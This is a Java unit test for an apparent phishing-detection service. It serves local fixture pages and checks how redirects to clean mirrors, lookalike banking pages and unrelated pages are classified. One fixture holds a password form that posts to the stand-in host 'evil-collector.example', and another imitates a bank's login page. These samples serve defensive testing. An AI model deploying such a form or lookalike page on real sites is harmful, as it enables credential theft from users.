package com.phishguard.service;

import com.phishguard.analyzer.PlaywrightBehaviorAnalyzer;
import com.phishguard.analyzer.SafeWebContentAnalyzer;
import com.phishguard.analyzer.SslAndDomainAnalyzer;
import com.phishguard.analyzer.TyposquattingDetector;
import com.phishguard.comparison.WebsiteComparisonServiceImpl;
import com.phishguard.config.DemoModeProperties;
import com.sun.net.httpserver.HttpServer;
import java.io.IOException;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.util.List;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.springframework.test.util.ReflectionTestUtils;

import static org.junit.jupiter.api.Assertions.*;

class RelatedSiteRedirectServiceTest {

    private static HttpServer server;
    private static int port;

    private static final String CLEAN_HTML = """
        <html><head><title>Horizon Mirror Portal</title></head>
        <body><h1>Horizon Mirror Portal</h1><p>Welcome to Horizon regional documentation and public knowledge base.</p></body></html>
        """;

    @BeforeAll
    static void startServer() throws IOException {
        server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        port = server.getAddress().getPort();
        server.createContext("/demo/site-a", ex -> respondHtml(ex, CLEAN_HTML));
        server.createContext("/demo/site-a-mirror", ex -> respondHtml(ex, CLEAN_HTML));
        server.createContext("/demo/site-a-phish-mirror", ex -> respondHtml(ex, """
            <html><head><title>Horizon Mirror Portal</title></head>
            <body><h1>Horizon Mirror Portal</h1>
              <p>Welcome to Horizon regional documentation and public knowledge base.</p>
              <form action="http://evil-collector.example/collect" method="post"><input type="password" name="pwd"/></form>
            </body></html>
            """));
        server.createContext("/demo/site-a-brand-mismatch", ex -> respondHtml(ex, """
            <html><head><title>SBI Net Banking - Login</title></head>
            <body><h1>SBI Net Banking</h1><p>Sign in to verify your account.</p></body></html>
            """));
        server.createContext("/demo/unrelated", ex -> respondHtml(ex, """
            <html><head><title>Totally Unrelated Sweepstakes</title></head>
            <body><div>Claim prize now!</div><span>Random promo</span></body></html>
            """));
        server.start();
    }

    @AfterAll
    static void stopServer() {
        if (server != null) server.stop(0);
    }

    private static void respondHtml(com.sun.net.httpserver.HttpExchange ex, String html) throws IOException {
        byte[] b = html.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().add("Content-Type", "text/html; charset=UTF-8");
        ex.sendResponseHeaders(200, b.length);
        try (OutputStream os = ex.getResponseBody()) { os.write(b); }
    }

    private RelatedSiteRedirectService createService() {
        DemoModeProperties demoProps = new DemoModeProperties();
        demoProps.setEnabled(true);
        demoProps.setAllowedFixtures(List.of("http://localhost:" + port + "/demo/", "http://127.0.0.1:" + port + "/demo/"));

        SafeWebContentAnalyzer web = new SafeWebContentAnalyzer();
        ReflectionTestUtils.setField(web, "demoModeProperties", demoProps);

        PlaywrightBehaviorAnalyzer pw = new PlaywrightBehaviorAnalyzer();
        ReflectionTestUtils.setField(pw, "enabled", false); // Fast static+domain child check in unit test
        ReflectionTestUtils.setField(pw, "demoModeProperties", demoProps);

        RelatedSiteRedirectService svc = new RelatedSiteRedirectService(
            web, pw, new SslAndDomainAnalyzer(), new TyposquattingDetector(), new WebsiteComparisonServiceImpl(null)
        );
        ReflectionTestUtils.setField(svc, "demoModeProperties", demoProps);
        return svc;
    }

    @Test
    void cleanMirrorIsRelatedSiteRedirect() {
        var svc = createService();
        var originWeb = new SafeWebContentAnalyzer.WebContentResult(
            "Horizon Mirror Portal", 0, "http://localhost:" + port + "/demo/site-a", false, 0, 0, false,
            List.of(), List.of(), List.of(), "h1", "d1", false, List.of(), 200, false, true, null,
            "Horizon Mirror Portal Welcome to Horizon regional documentation and public knowledge base.", "h1>p"
        );
        var res = svc.evaluateRedirect(
            "http://localhost:" + port + "/demo/site-a", originWeb, "Horizon Mirror Portal", null,
            "http://127.0.0.1:" + port + "/demo/site-a-mirror"
        );
        assertTrue(res.relatedSite());
        assertEquals("RELATED_SITE_REDIRECT", res.category());
        assertEquals("INFO", res.tier());
        assertEquals(0, res.scoreContribution());
        assertEquals("CLEAN", res.destinationVerdict());
    }

    @Test
    void mirrorWithExternalPasswordFormStaysStrong() {
        var svc = createService();
        var originWeb = new SafeWebContentAnalyzer.WebContentResult(
            "Horizon Mirror Portal", 0, "http://localhost:" + port + "/demo/site-a", false, 0, 0, false,
            List.of(), List.of(), List.of(), "h1", "d1", false, List.of(), 200, false, true, null,
            "Horizon Mirror Portal Welcome to Horizon regional documentation and public knowledge base.", "h1>p"
        );
        var res = svc.evaluateRedirect(
            "http://localhost:" + port + "/demo/site-a", originWeb, "Horizon Mirror Portal", null,
            "http://127.0.0.1:" + port + "/demo/site-a-phish-mirror"
        );
        assertFalse(res.relatedSite());
        assertEquals("STRONG", res.tier());
        assertTrue(res.scoreContribution() >= 20);
        assertTrue(res.destinationVerdict().contains("password form"));
    }

    @Test
    void differentBrandOrLookalikeStaysStrong() {
        var svc = createService();
        var originWeb = new SafeWebContentAnalyzer.WebContentResult(
            "Horizon Mirror Portal", 0, "http://localhost:" + port + "/demo/site-a", false, 0, 0, false,
            List.of(), List.of(), List.of(), "h1", "d1", false, List.of(), 200, false, true, null,
            "Horizon Mirror Portal Welcome to Horizon regional documentation and public knowledge base.", "h1>p"
        );
        var res = svc.evaluateRedirect(
            "http://localhost:" + port + "/demo/site-a", originWeb, "Horizon Mirror Portal", null,
            "http://127.0.0.1:" + port + "/demo/site-a-brand-mismatch"
        );
        assertFalse(res.relatedSite());
        assertEquals("STRONG", res.tier());
    }

    @Test
    void unrelatedPageStaysUnexpectedRedirect() {
        var svc = createService();
        var originWeb = new SafeWebContentAnalyzer.WebContentResult(
            "Horizon Mirror Portal", 0, "http://localhost:" + port + "/demo/site-a", false, 0, 0, false,
            List.of(), List.of(), List.of(), "h1", "d1", false, List.of(), 200, false, true, null,
            "Horizon Mirror Portal Welcome to Horizon regional documentation and public knowledge base.", "h1>p"
        );
        var res = svc.evaluateRedirect(
            "http://localhost:" + port + "/demo/site-a", originWeb, "Horizon Mirror Portal", null,
            "http://127.0.0.1:" + port + "/demo/unrelated"
        );
        assertFalse(res.relatedSite());
        assertEquals("UNEXPECTED_REDIRECT", res.category());
        assertEquals("STRONG", res.tier());
    }

    @Test
    void unreachableDestinationIsNotDowngraded() {
        var svc = createService();
        var originWeb = new SafeWebContentAnalyzer.WebContentResult(
            "Horizon Mirror Portal", 0, "http://localhost:" + port + "/demo/site-a", false, 0, 0, false,
            List.of(), List.of(), List.of(), "h1", "d1", false, List.of(), 200, false, true, null,
            "Horizon Mirror Portal", "h1"
        );
        var res = svc.evaluateRedirect(
            "http://localhost:" + port + "/demo/site-a", originWeb, "Horizon Mirror Portal", null,
            "https://nonexistent-unreachable-host.invalid/target"
        );
        assertFalse(res.relatedSite());
        assertEquals("STRONG", res.tier());
        assertTrue(res.destinationVerdict().contains("destination not verified"));
    }
}
